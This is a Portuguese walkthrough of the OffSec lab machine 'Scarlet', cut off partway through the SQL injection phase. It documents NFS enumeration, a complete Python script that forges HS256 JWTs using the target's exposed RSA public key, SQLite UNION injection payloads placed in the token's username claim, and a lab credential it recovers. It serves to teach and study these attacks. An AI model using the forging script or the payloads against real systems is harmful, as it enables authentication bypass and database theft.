---
tags:
  - offsec
  - pg-practice
  - jwt
  - sqli
  - nfs
  - zipcrypto
  - bkcrack
alvo: 192.168.134.222
hostname: scarlet.local
servico: NFS, Express/Node.js, JWT, SQLite, SSH
cve: N/A
nivel: intermediário
status: concluído
data: 2026-07-17
---

# Scarlet — JWT HS/RSA, SQLi no claim e ataque de texto plano ao ZipCrypto

## Como usar este documento

Este documento reconstrói a investigação real em ordem cronológica. Execute os comandos na máquina atacante, salvo quando o texto identificar explicitamente um comando transportado por SSH. Os valores são os reais desta sessão. As saídas reduzidas são marcadas como truncadas; nenhuma saída foi inventada.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`jwt_forge.py`).

## Índice

- [Como pensar: mapa mental](#como-pensar-mapa-mental)
- [Pré-requisitos e contexto](#pré-requisitos-e-contexto)
- [Trilha completa para iniciante: Firefox + Terminal](#trilha-completa-para-iniciante-firefox--terminal)
- [Fase 1 — Descobrir rota e serviços](#fase-1--descobrir-rota-e-serviços)
- [Fase 2 — Enumerar NFS e aplicação web](#fase-2--enumerar-nfs-e-aplicação-web)
- [Fase 3 — Obter um JWT legítimo](#fase-3--obter-um-jwt-legítimo)
- [Fase 4 — Forjar JWT por confusão HS/RSA](#fase-4--forjar-jwt-por-confusão-hsrsa)
- [Fase 5 — Explorar SQLi no claim](#fase-5--explorar-sqli-no-claim)
- [Fase 6 — Acessar o host como brian](#fase-6--acessar-o-host-como-brian)
- [Fase 7 — Recuperar o backup e atacar ZipCrypto](#fase-7--recuperar-o-backup-e-atacar-zipcrypto)
- [Fase 8 — Validar root e provas](#fase-8--validar-root-e-provas)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correções](#causa-raiz-e-correções)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Limpeza](#limpeza)

## Como pensar: mapa mental

```text
Nmap
  ├── 80/tcp → scarlet.local → Express → cookie JWT RS256
  └── 2049/tcp → /mnt/share → public.key RSA
                                     │
                                     ▼
                    servidor aceita RS256 e HS256
                                     │
                  chave pública vira segredo do HMAC
                                     │
                                     ▼
                     JWT HS256 controlado pelo atacante
                                     │
                     claim username entra em SQL por concatenação
                                     │
                                     ▼
                       UNION SELECT → brian:senha
                                     │
                                     ▼
                         SSH brian → /opt/backup.zip
                                     │
                    ativo web em claro = plaintext conhecido
                                     │
                                     ▼
                       bkcrack → estado interno ZipCrypto
                                     │
                                     ▼
                       id_rsa de root → SSH → uid=0
```

O raciocínio central é combinar vulnerabilidades. A chave pública RSA não é secreta e, sozinha, isso é normal. O problema surge porque o verificador também aceita `HS256`: nesse algoritmo, a mesma sequência de bytes é tratada como segredo HMAC. Depois da autenticação forjada, o valor confiado do claim `username` é concatenado em SQL. Por fim, ZipCrypto funciona como um fluxo pseudoaleatório fraco: conhecendo plaintext e ciphertext correspondentes, é possível recuperar seu estado interno sem descobrir a senha original.

## Pré-requisitos e contexto

| Item | Valor real / versão | Objetivo |
|---|---|---|
| Alvo | `192.168.134.222` | Máquina autorizada do laboratório |
| Atacante | `192.168.45.240`, interface `tun0` | Origem escolhida pela rota até o alvo |
| Nmap | 7.99 | Descoberta de portas e serviços |
| curl | 8.20.0 | Requisições HTTP reproduzíveis |
| showmount | nfs-utils 2.9.1 | Enumerar exports NFS |
| feroxbuster | 2.13.1 | Descobrir rotas web |
| Python | 3.13.14 | Criar o JWT HS256 sem dependências externas |
| OpenSSL | 3.6.3 | Inspecionar a chave RSA |
| sshpass | 1.10 | Validar credenciais SSH de forma não interativa |
| Info-ZIP | Zip 3.0 / UnZip 6.00 | Listar e preparar o plaintext comprimido |
| bkcrack | 1.8.1 | Ataque de plaintext conhecido ao ZipCrypto |

Referência técnica usada para selecionar e operar o `bkcrack`: https://github.com/kimci86/bkcrack

## Trilha completa para iniciante: Firefox + Terminal

Esta seção existe porque a máquina atacante do aluno é um Kali com interface gráfica. Ela mostra como chegar visualmente aos mesmos resultados. A investigação real desta sessão foi headless com `curl`; por isso, a interface e a automação são distinguidas sem ambiguidade.

> **Não executado nesta máquina — alternativa didática**: os cliques no Firefox descritos nesta seção são uma rota GUI equivalente. Os comandos marcados como “Como eu fiz” foram efetivamente executados e suas saídas aparecem nas fases cronológicas seguintes.

Referências da própria Mozilla para a interface usada: o painel **Storage** lista cookies por domínio e seus campos; a documentação também descreve a edição por duplo clique. Consulte https://firefox-source-docs.mozilla.org/devtools-user/storage_inspector/ e https://firefox-source-docs.mozilla.org/devtools-user/migrating_from_firebug/#edit-cookies.

### GUI 1 — Entender as duas janelas

🖥️ **Na interface (jeito simples)**

1. Abra o aplicativo **Terminal** do Kali. É nele que entram comandos como `nmap`, `mount`, `python3`, `ssh` e `bkcrack`.
2. Abra o **Firefox**. Ele será usado para cadastro, login, visualização do portal e troca do cookie JWT.
3. Não confunda os contextos:
   - comandos digitados no Terminal são locais, exceto depois de abrir SSH;
   - URLs são abertas no Firefox;
   - o painel Storage do Firefox altera cookies somente do domínio selecionado;
   - comandos entre aspas no final de `ssh usuário@alvo 'comando'` rodam no alvo.

🤖 **Como eu fiz (headless/script)**

Usei `curl` para enviar as mesmas requisições HTTP e salvar cabeçalhos/HTML em `/root/lab-192.168.134.222/evidence/`. Isso tornou status, cookies e respostas auditáveis.

### GUI 2 — Resolver `scarlet.local`

🖥️ **Na interface (jeito simples)**

1. No Firefox, abra `http://192.168.134.222/`.
2. A página tenta enviar o navegador para `http://scarlet.local`.
3. Se aparecer “Server Not Found”, o Kali ainda não sabe qual IP corresponde ao nome.
4. No Terminal, abra `/etc/hosts` com privilégios administrativos e acrescente uma linha:

   ```text
   192.168.134.222 scarlet.local
   ```

5. Salve o arquivo e recarregue `http://scarlet.local/` no Firefox.

O arquivo `hosts` é uma agenda local: ele diz ao sistema “quando alguém pedir `scarlet.local`, use este IP”, sem depender de DNS externo.

🤖 **Como eu fiz (headless/script)**

Adicionei a mesma associação por patch controlado em `/etc/hosts` depois de o HTML real revelar o hostname. A descoberta que a motivou foi:

```bash
curl -i --max-time 15 http://192.168.134.222/
```

### GUI 3 — Cadastro e login pelo Firefox

🖥️ **Na interface (jeito simples)**

1. Na página inicial, clique em **Author's Portal**. O site leva a `/login` porque ainda não existe sessão.
2. Clique em **Signup now**.
3. Em **Username**, digite `scarletlab`.
4. Em **Password**, digite `LabPass2026!`.
5. Clique em **Register**. A mensagem esperada é “Registered successfully”.
6. Volte ao formulário de login, use os mesmos dados e clique em **Login**.
7. O Firefox deve abrir `/portal` e mostrar `Hey scarletlab`.

O cadastro não é a vulnerabilidade: ele cria uma sessão legítima para ensinar qual objeto será falsificado depois.

🤖 **Como eu fiz (headless/script)**

```bash
curl -i -d 'username=scarletlab&password=LabPass2026!&register=Register' http://scarlet.local/login
curl -i -c /root/lab-192.168.134.222/evidence/cookies-login.txt -d 'username=scarletlab&password=LabPass2026!&login=Login' http://scarlet.local/login
```

### GUI 4 — Encontrar e reconhecer o JWT

🖥️ **Na interface (jeito simples)**

1. Com `/portal` aberto, pressione `F12`.
2. Na caixa de ferramentas do Firefox, abra a aba **Storage**. Se ela não estiver visível, procure-a no menu `»` das ferramentas.
3. Na árvore à esquerda, expanda **Cookies** e selecione `http://scarlet.local`.
4. Na tabela central, selecione a linha cujo **Name** é `session`.
5. Observe o campo **Value**. Um JWT tem três partes separadas por pontos:

   ```text
   header.payload.signature
   ```

6. O começo `eyJhbGciOiJSUzI1Ni...` é Base64url e corresponde ao header que declara `RS256`.
7. Copie o valor completo para um arquivo de notas temporário; não copie apenas o trecho visível da célula.

Por que olhar isso? Primeiro se aprende o formato normal. Depois fica fácil comparar: o token legítimo declara `RS256`, enquanto o forjado declara `HS256`.

🤖 **Como eu fiz (headless/script)**

O `curl -i -c ...` registrou o cabeçalho `Set-Cookie: session=...` e salvou o valor completo em `cookies-login.txt`.

### GUI 5 — Gerar o JWT HS256 e colocá-lo no Firefox

🖥️ **Na interface (jeito simples)**

1. Mantenha o Firefox aberto no painel **Storage**.
2. No Terminal, execute:

   ```bash
   /root/lab-192.168.134.222/jwt_forge.py scarletlab
   ```

3. O Terminal imprime uma única linha longa. Selecione-a por completo e copie com `Ctrl+Shift+C`.
4. Volte a **Storage → Cookies → http://scarlet.local**.
5. Na linha `session`, dê duplo clique na célula **Value**.
6. Apague o valor antigo, cole o token HS256 e confirme com `Enter`.
7. Recarregue `/portal` com `Ctrl+R`.
8. Se continuar aparecendo `Hey scarletlab`, o resultado é importante: a aplicação aceitou um token que não foi produzido por sua chave privada RSA.

Se a edição por duplo clique não funcionar na versão instalada, use o Console do Firefox na própria página porque o cookie observado não possui `HttpOnly`: digite `document.cookie = "session=TOKEN_COPIADO; path=/"`, substituindo `TOKEN_COPIADO` pelo valor integral. Essa alternativa serve apenas para a reprodução GUI.

🤖 **Como eu fiz (headless/script)**

Enviei o mesmo valor diretamente no cabeçalho da requisição:

```bash
curl -i --cookie 'session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InNjYXJsZXRsYWIiLCJpYXQiOjE3ODQzMDczNjh9.gblO66Gl7nThLwBojYy469b2Ddv_bGpPcn0OceUdEj0' http://scarlet.local/portal
```

### GUI 6 — Ver a SQLi como mudança de comportamento

🖥️ **Na interface (jeito simples)**

Repita o ciclo “gerar no Terminal → copiar → editar cookie no Storage → recarregar portal” para cada claim. Não pule direto ao payload final; as diferenças ensinam como a descoberta funciona.

1. Usuário inexistente:

   ```bash
   /root/lab-192.168.134.222/jwt_forge.py doesnotexist_2026
   ```

   Depois de colar e recarregar, a página informa que o usuário não existe.

2. Uma aspa isolada:

   ```bash
   /root/lab-192.168.134.222/jwt_forge.py "'"
   ```

   Depois de colar e recarregar, a resposta muda para erro interno. A aspa quebrou a sintaxe SQL.

3. Condição sempre verdadeira:

   ```bash
   /root/lab-192.168.134.222/jwt_forge.py "' OR 1=1-- -"
   ```

   O portal mostra `Hey brian`, a primeira linha retornada. Isso confirma que o claim controla a consulta.

4. Três colunas com marcador:

   ```bash
   /root/lab-192.168.134.222/jwt_forge.py "' UNION SELECT 'marker','x','y'-- -"
   ```

   A página mostra `Hey marker`: o `UNION` tem três colunas e a primeira é refletida.

🤖 **Como eu fiz (headless/script)**

Gerei cada token em laço, usei `curl --cookie` e comparei status HTTP, número de bytes e o trecho `Hey`. As respostas reais estão detalhadas na Fase 5.

### GUI 7 — Mostrar as credenciais de brian no portal

🖥️ **Na interface (jeito simples)**

1. No Terminal, gere o token final:

   ```bash
   /root/lab-192.168.134.222/jwt_forge.py "' UNION SELECT username||':'||password,'x',id FROM users WHERE username='brian'-- -"
   ```

2. Copie a linha inteira.
3. No Firefox, substitua novamente o valor do cookie `session`.
4. Recarregue `/portal`.
5. Leia o texto depois de `Hey`. O portal exibirá `brian:Standingbytheseaside12`.

O navegador não “executa SQL”. Ele apenas transporta o cookie. O servidor valida o JWT, extrai `username`, monta SQL inseguro e devolve a primeira coluna dentro do HTML.

🤖 **Como eu fiz (headless/script)**

O token foi enviado por `curl`; o HTML bruto preservado mostrou exatamente o mesmo texto refletido.

### GUI 8 — Do navegador ao shell e ao root

🖥️ **Na interface (jeito simples)**

A partir daqui o navegador cumpriu seu papel. Volte ao aplicativo Terminal do Kali:

1. Acesse `brian` por SSH com a senha exibida no portal.
2. Enumere o diretório pessoal e procure backups conforme as Fases 6 e 7.
3. Copie `/opt/backup.zip` com `scp`.
4. Obtenha o ativo web em claro e execute `bkcrack` localmente.
5. Aplique `chmod 600` à chave extraída.
6. Conecte-se como root usando `ssh -i`.

O Terminal continua sendo uma interface gráfica — a diferença é que o programa dentro da janela interpreta comandos. Após `ssh brian@192.168.134.222`, o prompt passa a representar o alvo; sair com `exit` retorna ao Kali.

🤖 **Como eu fiz (headless/script)**

Usei conexões SSH não interativas com comandos completos e salvei cada saída em arquivos de evidência. As Fases 6–8 mostram os transportes reais, distinguem shell local/remoto e explicam todos os parâmetros.

## Fase 1 — Descobrir rota e serviços

### 1.1 Origem de rede

**Objetivo:** identificar qual interface e IP local alcançam o alvo antes de usar qualquer valor ambiental.

**O que fazer — shell da máquina atacante:**

```bash
ip -br addr
ip route get 192.168.134.222
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip` | Consulta a pilha de rede local | Revela interfaces e rotas reais |
| `-br` | Exibe formato resumido | Facilita correlacionar interface e endereço |
| `addr` | Lista endereços | Mostra o IP de cada interface |
| `route get` | Simula a seleção de rota | Descobre interface, gateway e IP de origem para o alvo |
| `192.168.134.222` | Destino consultado | Evita escolher uma interface apenas por aparência |

**Saída obtida:**

```text
tun0             UNKNOWN        192.168.45.240/24 fe80::ba0e:8eb2:4dd3:b419/64
192.168.134.222 via 192.168.45.254 dev tun0 src 192.168.45.240 uid 0
    cache
```

**O que observar:** `dev tun0 src 192.168.45.240` prova a origem de rede usada nesta sessão.

**Por quê / Decisão:** qualquer callback deveria usar `192.168.45.240`; a cadeia acabou não exigindo reverse shell.

### 1.2 Varredura TCP completa

**Objetivo:** encontrar toda a superfície TCP antes de aprofundar serviços individuais.

```bash
nmap -Pn -p- --min-rate 3000 -T4 -oA /root/lab-192.168.134.222/evidence/01-nmap-all 192.168.134.222
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-Pn` | Não depende de ping | O alvo já foi fornecido como ativo no laboratório |
| `-p-` | Varre as 65535 portas TCP | Evita perder serviços fora do conjunto padrão |
| `--min-rate 3000` | Solicita taxa mínima de pacotes | Acelera a descoberta na VPN do lab |
| `-T4` | Usa temporização agressiva controlada | Adequada para ambiente autorizado |
| `-oA caminho` | Salva nos formatos normal, XML e grepable | Preserva evidência bruta |
| `192.168.134.222` | IP do alvo | Escopo explícito desta máquina |

**Saída obtida:**

```text
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
111/tcp   open  rpcbind
2049/tcp  open  nfs
35937/tcp open  unknown
41929/tcp open  unknown
45985/tcp open  unknown
50899/tcp open  unknown
51567/tcp open  unknown
```

**O que observar:** `111/2049` formam a pista de NFS; as portas altas costumam ser serviços RPC auxiliares.

### 1.3 Detalhar somente as portas descobertas

**Objetivo:** identificar versões e executar scripts NSE padrão nas portas que a etapa anterior revelou.

```bash
nmap -Pn -sC -sV -p22,80,111,2049,35937,41929,45985,50899,51567 -oA /root/lab-192.168.134.222/evidence/02-nmap-detail 192.168.134.222
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sC` | Executa scripts NSE padrão | Coleta metadados de SSH, HTTP e RPC |
| `-sV` | Detecta versões | Diferencia os daemons por banner/comportamento |
| `-p22,...` | Limita às portas reais descobertas | Segunda etapa direcionada e reproduzível |
| `-oA` | Salva três formatos | Mantém a evidência da enumeração detalhada |

**Saída obtida:**

```text
22/tcp    open  ssh      OpenSSH 8.9p1 Ubuntu 3
80/tcp    open  http     nginx 1.18.0 (Ubuntu)
111/tcp   open  rpcbind  2-4
2049/tcp  open  nfs_acl  3
35937/tcp open  nlockmgr 1-4
41929/tcp open  mountd   1-3
45985/tcp open  mountd   1-3
50899/tcp open  status   1
51567/tcp open  mountd   1-3
```

**Por quê / Decisão:** NFS poderia expor material sensível, enquanto HTTP seria o provável ponto de autenticação. Ambos foram investigados.

## Fase 2 — Enumerar NFS e aplicação web

### 2.1 Descobrir o export

**Objetivo:** pedir ao `mountd` a lista de compartilhamentos exportados.

```bash
showmount -e 192.168.134.222
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `showmount` | Consulta o serviço NFS/mountd | Converte a pista de 2049 em caminhos montáveis |
| `-e` | Lista exports | Mostra caminho e restrição de clientes |
| IP | Servidor NFS | Mantém a consulta no alvo autorizado |

**Saída obtida:**

```text
Export list for 192.168.134.222:
/mnt/share *
```

**O que observar:** `*` significa que o export aceita qualquer cliente alcançável.

### 2.2 Montar inicialmente como somente leitura

**Objetivo:** inspecionar o export sem alterar seu conteúdo.

```bash
mkdir -p /root/lab-192.168.134.222/nfs
mount -t nfs -o ro,nfsvers=3 192.168.134.222:/mnt/share /root/lab-192.168.134.222/nfs
find /root/lab-192.168.134.222/nfs -maxdepth 4 -printf '%M %u:%g %s %TY-%Tm-%Td %TH:%TM %p\n'
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `mkdir -p` | Cria o ponto de montagem e aceita diretório já existente | Prepara um caminho local dedicado |
| `mount -t nfs` | Monta um filesystem NFS | Acessa o export remoto como árvore local |
| `-o ro,nfsvers=3` | Somente leitura, protocolo NFSv3 | Preserva o alvo e compatibiliza com o serviço enumerado |
| `servidor:/mnt/share` | Origem remota | Export revelado por `showmount` |
| `find caminho` | Percorre a árvore montada | Revela arquivos sem adivinhar nomes |
| `-maxdepth 4` | Limita a profundidade | Mantém a enumeração pequena e focada |
| `-printf` | Define metadados e caminho exibidos | Registra permissões, dono, tamanho, data e nome |
| `\n` | Quebra de linha interpretada pelo `find` | Separa cada resultado |

**Saída obtida:**

```text
drwxrwxrwx nobody:nogroup 4096 2022-07-18 04:20 /root/lab-192.168.134.222/nfs
drwxr-xr-x root:root 4096 2022-07-18 04:20 /root/lab-192.168.134.222/nfs/essentials
-rwxrwxrwx nobody:nogroup 800 2022-07-18 04:20 /root/lab-192.168.134.222/nfs/essentials/public.key
```

### 2.3 Identificar a chave

**Objetivo:** confirmar formato, tamanho e fingerprint do material exposto.

```bash
file /root/lab-192.168.134.222/nfs/essentials/public.key
sha256sum /root/lab-192.168.134.222/nfs/essentials/public.key
openssl pkey -pubin -in /root/lab-192.168.134.222/nfs/essentials/public.key -text -noout
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `file` | Detecta o tipo pelo conteúdo | Não confia apenas na extensão `.key` |
| `sha256sum` | Calcula hash SHA-256 | Identifica exatamente os bytes usados no HMAC |
| `openssl pkey` | Analisa chaves | Confirma que é uma chave pública RSA válida |
| `-pubin` | Trata a entrada como chave pública | Corresponde ao arquivo encontrado |
| `-in caminho` | Seleciona o arquivo | Usa o artefato do NFS |
| `-text` | Mostra parâmetros legíveis | Revela tamanho e expoente |
| `-noout` | Não reimprime a chave codificada | Mantém a saída focada nos parâmetros |

**Saída obtida:**

```text
/root/lab-192.168.134.222/nfs/essentials/public.key: OpenSSH public key
fe240eecd0977c475e560bc5b0089ab01dd90a180e239d6498271ef1bb4ffedd  /root/lab-192.168.134.222/nfs/essentials/public.key
Public-Key: (4096 bit)
Exponent: 65537 (0x10001)
```

**O que observar:** o conteúdo real começa com `-----BEGIN PUBLIC KEY-----`; os 800 bytes exatos serão reutilizados como segredo HMAC.

### 2.4 Descobrir o virtual host e rotas

**Objetivo:** verificar a resposta raiz e enumerar caminhos do hostname correto.

```bash
curl -i --max-time 15 http://192.168.134.222/
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl` | Cliente HTTP de linha de comando | Mostra resposta exata sem depender de navegador |
| `-i` | Inclui cabeçalhos | Revela servidor, status e redirecionamentos |
| `--max-time 15` | Limita a requisição a 15 segundos | Evita bloqueio indefinido |
| URL | Recurso consultado | Testa primeiro o IP descoberto |

**Saída obtida:**

```http
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)

<script>window.location.replace("http://scarlet.local");</script>
```

O hostname foi associado ao IP em `/etc/hosts` e então usado no restante da investigação.

**Objetivo:** descobrir endpoints e ativos sem assumir a estrutura da aplicação.

```bash
feroxbuster -u http://scarlet.local/ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -x php,txt -t 30 --no-recursion -o /root/lab-192.168.134.222/evidence/11-ferox.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-u` | Define a URL-base | Usa o virtual host correto |
| `-w` | Define a wordlist | Testa nomes comuns de conteúdo web |
| `-x php,txt` | Acrescenta extensões | Cobre arquivos frequentemente interessantes |
| `-t 30` | Usa 30 workers | Equilibra velocidade e estabilidade no lab |
| `--no-recursion` | Não recursa em cada diretório | Primeira passagem controlada |
| `-o` | Salva a saída | Preserva o resultado integral |

**Saída obtida:**

```text
200 GET 3830c http://scarlet.local/login
302 GET   28c http://scarlet.local/portal => http://scarlet.local/login
301 GET  177c http://scarlet.local/views => http://scarlet.local/views/
301 GET  181c http://scarlet.local/helpers => http://scarlet.local/helpers/
```

> Saída truncada — a real é maior e está em `/root/lab-192.168.134.222/evidence/11-ferox.txt`.

**Por quê / Decisão:** `/portal` exige autenticação e `/login` implementa cadastro/login. Era necessário observar um token legítimo.

## Fase 3 — Obter um JWT legítimo

### 3.1 Cadastrar usuário controlado

**Objetivo:** criar uma conta normal para observar o protocolo legítimo antes de forjar qualquer token.

```bash
curl -i -d 'username=scarletlab&password=LabPass2026!&register=Register' http://scarlet.local/login
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-i` | Mostra cabeçalhos HTTP | Permite ver status e `Location` |
| `-d` | Envia formulário por POST | Replica os campos encontrados no HTML |
| `&` dentro de aspas | Separa campos URL-encoded | As aspas impedem o shell de interpretar `&` como background |
| `register=Register` | Seleciona o ramo de cadastro | Campo do botão do formulário |

**Saída obtida:**

```http
HTTP/1.1 302 Found
Location: /login?error=Registered%20successfully&type=success
```

### 3.2 Efetuar login e capturar o cookie

**Objetivo:** obter um JWT real RS256 para identificar header, claim e nome do cookie.

```bash
curl -i -c /root/lab-192.168.134.222/evidence/cookies-login.txt -d 'username=scarletlab&password=LabPass2026!&login=Login' http://scarlet.local/login
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-c arquivo` | Salva cookies recebidos | Preserva o token legítimo |
| `-d` | Envia POST URL-encoded | Autentica pelo formulário |
| `&` entre campos | Separa os pares | Fica literal por estar dentro de aspas simples |
| `login=Login` | Seleciona o ramo de login | Corresponde ao botão HTML |

**Saída obtida:**

```http
HTTP/1.1 302 Found
Set-Cookie: session=eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InNjYXJsZXRsYWIiLCJpYXQiOjE3ODQzMDczMjB9.[assinatura]; Max-Age=900; Path=/
Location: /portal
```

> Saída truncada — a assinatura RS256 completa foi preservada em `/root/lab-192.168.134.222/evidence/17-login-valid.txt`.

**O que observar:** o header decodificado declara `RS256`; o payload contém apenas `username` e `iat`; o cookie chama-se `session`.

## Fase 4 — Forjar JWT por confusão HS/RSA

### 4.1 Conceito da vulnerabilidade

`RS256` é assimétrico: a chave privada assina e a pública verifica. `HS256` é simétrico: o mesmo segredo assina e verifica. Se o backend aceita ambos e passa a chave pública para uma biblioteca que trata `HS256` como HMAC, o atacante pode assinar com a chave pública — material que já é público — e o servidor aceitará.

Analogia: no modo RSA, a chave pública funciona como uma lupa que confirma um selo produzido apenas pela matriz privada. No modo HMAC, o mesmo arquivo vira a própria matriz do selo. Aceitar que o documento escolha o modo muda completamente o papel da chave.

### 4.2 Script integral usado

Artefato criado na máquina atacante em `/root/lab-192.168.134.222/jwt_forge.py` por patch no workspace. Ele usa apenas a biblioteca padrão do Python.

```python
#!/usr/bin/env python3
"""Forge an HS256 JWT using the target's exposed RSA public key as HMAC secret."""

import argparse
import base64
import hashlib
import hmac
import json
import time


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("username", help="exact value placed in the username claim")
    parser.add_argument(
        "--key",
        default="/root/lab-192.168.134.222/nfs/essentials/public.key",
        help="RSA public key reused as the HMAC secret",
    )
    args = parser.parse_args()

    with open(args.key, "rb") as key_file:
        secret = key_file.read()

    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"username": args.username, "iat": int(time.time())}
    encoded_header = b64url(json.dumps(header, separators=(",", ":")).encode())
    encoded_payload = b64url(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{encoded_header}.{encoded_payload}".encode()
    signature = hmac.new(secret, signing_input, hashlib.sha256).digest()
    print(f"{encoded_header}.{encoded_payload}.{b64url(signature)}")


if __name__ == "__main__":
    main()
```

| Elemento do script | Função | Por que é necessário |
|---|---|---|
| `b64url` | Base64 URL-safe sem `=` | JWT usa esse alfabeto e remove padding |
| `separators=(",", ":")` | Serializa JSON compacto | Produz exatamente os bytes assinados |
| `header alg=HS256` | Escolhe HMAC-SHA256 | Aciona a confusão de algoritmo |
| `username` | Claim controlado | Mais tarde transportará a SQLi |
| `iat` | Timestamp de emissão | Mantém o formato observado no token legítimo |
| `hmac.new(..., hashlib.sha256)` | Calcula a assinatura | Usa os bytes da chave pública como segredo |
| `header.payload.signature` | Monta o JWT | Formato que o cookie `session` espera |

**Verificação real do artefato:**

```bash
ls -l /root/lab-192.168.134.222/jwt_forge.py
sha256sum /root/lab-192.168.134.222/jwt_forge.py
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -l` | Mostra existência, tamanho e permissões | Confirma o ciclo de vida do script |
| `sha256sum` | Identifica seu conteúdo | Vincula execução ao código documentado |

**Saída obtida:**

```text
-rwxrwxr-x 1 root root 1239 Jul 17 12:55 /root/lab-192.168.134.222/jwt_forge.py
d2aba949e18e9a9904793d74a5437f1d7d605227929e697f35a6d73d9a5ead40  /root/lab-192.168.134.222/jwt_forge.py
```

### 4.3 Testar o token forjado

**Objetivo:** validar a vulnerabilidade primeiro com um valor benigno conhecido.

```bash
/root/lab-192.168.134.222/jwt_forge.py scarletlab
```

| Argumento | O que faz | Por que usamos aqui |
|---|---|---|
| `scarletlab` | Define o claim `username` | A conta existe e isola a validação da assinatura |
| caminho do script | Executa o artefato local | Produz o JWT sem transmitir nada ainda |

O token produzido foi enviado no cabeçalho HTTP `Cookie: session=<token>` para `/portal`.

```bash
curl -i --cookie 'session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InNjYXJsZXRsYWIiLCJpYXQiOjE3ODQzMDczNjh9.gblO66Gl7nThLwBojYy469b2Ddv_bGpPcn0OceUdEj0' http://scarlet.local/portal
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `--cookie` | Envia o cookie HTTP | Transporta o JWT até o middleware |
| `session=` | Nome esperado pelo backend | Derivado do login legítimo |
| token HS256 | Valor assinado com `public.key` | Testa a confusão HS/RSA |
| `/portal` | Rota protegida | Só retorna a página se o token for aceito |

**Saída obtida:**

```http
HTTP/1.1 200 OK
X-Powered-By: Express

<strong>Hey scarletlab, <br>Wanna Publish a book ?</strong>
```

**Por quê / Decisão:** `HTTP 200` e o nome dentro do portal provaram que a assinatura HS256 foi aceita.

## Fase 5 — Explorar SQLi no claim

### 5.1 Encontrar um oráculo discriminante

Foram comparados três claims: usuário existente, inexistente e uma aspa simples. O script assinou cada valor e o token foi enviado como cookie.

**Saída obtida:**

```text
claim=scarletlab status=200 bytes=6315 Hey scarletlab
claim=doesnotexist_2026 status=200 bytes=289
claim=' status=500 bytes=487 <title>Error</title>
```

A resposta completa da aspa revelou:

```text
Error: SQLITE_ERROR: unrecognized token: &quot;&#39;&#39;&#39;&quot;
```

**O que observar:** um usuário inexistente gera resposta curta, enquanto uma aspa muda para erro SQLite. Isso diferencia falha lógica de falha sintática e prova que o claim alcança uma consulta SQL.

### 5.2 Descobrir comentário e número de colunas

**Objetivo:** fechar a string, comentar o sufixo e medir quantas expressões o `UNION` exige.

Os payloads abaixo foram colocados no argumento `username` do script, assinados e enviados por cookie:

```text
' OR 1=1-- -
' UNION SELECT 'marker'-- -
' UNION SELECT 'marker','x'-- -
' UNION SELECT 'marker','x','y'-- -
```

| Elemento SQL | O que faz | Por que usamos aqui |
|---|---|---|
| `'` inicial | Fecha a string original | Escapa do contexto de `username = '...'` |
| `OR 1=1` | Torna a condição verdadeira | Confirma controle da cláusula `WHERE` |
| `-- -` | Comenta o restante | Neutraliza a aspa adicionada pelo backend |
| `UNION SELECT` | Acrescenta uma linha controlada | Permite refletir dados do banco |
| `'marker'` | Marcador visível | Descobre qual coluna aparece no HTML |
| `'x','y'` | Preenche colunas extras | Faz o número de colunas coincidir |

**Saída obtida:**

```text
claim=' OR 1=1-- - status=200 bytes=6070 result=Hey brian
claim=' UNION SELECT 'marker'-- - status=500 bytes=232
claim=' UNION SELECT 'marker','x'-- - status=500 bytes=232
claim=' UNION SELECT 'marker','x','y'-- - status=200 bytes=6071 result=Hey marker
```

**Por quê / Decisão:** três expressões são necessárias, e a primeira coluna é refletida após `Hey`.

### 5.3 Fingerprint e schema SQLite

**Objetivo:** confirmar o SGBD e descobrir nomes/colunas sem adivinhação.

Payload realmente testado:

```sql
' UNION SELECT sqlite_version(),'x','y'-- -
```

**Saída obtida:**

```text
status=200 result=Hey 3.39.1
```

Payload usado para recuperar o DDL de `users` em uma única linha:

```sql
' UNION SELECT replace(sql,char(10),' '),'x','y' FROM sqlite_master WHERE name='users'-- -
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `sqlite_version()` | Retorna a versão do SQLite | Confirma o dialeto |
| `sqlite_master` | Catálogo interno do SQLite | Revela tabelas e DDL |
| `sql` | Coluna com o `CREATE TABLE` | Descobre a estrutura real |
| `replace(...,char(10),' ')` | Troca quebras de linha por espaços | Mantém o DDL legível no HTML |
| `WHERE name='users'` | Filtra a tabela de interesse | Evita misturar metadados |

**Saída obtida:**

```text
Hey CREATE TABLE "users" ( "username" TEXT, "password" TEXT, "id" INTEGER, PRIMARY KEY("id" AUTOINCREMENT) )
```

### 5.4 Extrair somente brian

**Objetivo:** concatenar os campos conhecidos na primeira coluna refletida.

```bash
/root/lab-192.168.134.222/jwt_forge.py "' UNION SELECT username||':'||password,'x',id FROM users WHERE username='brian'-- -"
